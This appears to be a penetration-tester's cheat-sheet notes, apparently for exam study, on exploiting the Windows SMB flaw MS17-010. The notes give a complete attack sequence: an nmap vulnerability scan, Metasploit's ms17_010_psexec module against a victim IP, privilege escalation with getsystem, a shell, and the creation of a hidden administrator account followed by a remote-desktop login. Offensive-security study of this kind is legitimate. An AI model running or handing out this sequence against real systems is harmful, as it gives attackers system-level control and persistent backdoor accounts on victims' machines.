## Note
* Not allow in exam
* Search vulnerabilites by `nmap -p 139,445 -script=smb-vuln*  victim_ip`


## MS17-010 - CVE-2017-0143
* msfconsole
* search ms17-010
* use windows/smb/ms17_010_psexec
* show options
* set RHOST victim_ip
* run
* getsystem <====== Escalate
* getuid <========Get current privilege
* sessions 1
* shell
* C:\WINNT\system32>net user newuser newpass /add
* C:\WINNT\system32>net localgroup administrators newuser /add
* rdesktop -u newuser -p newpass victim_ip
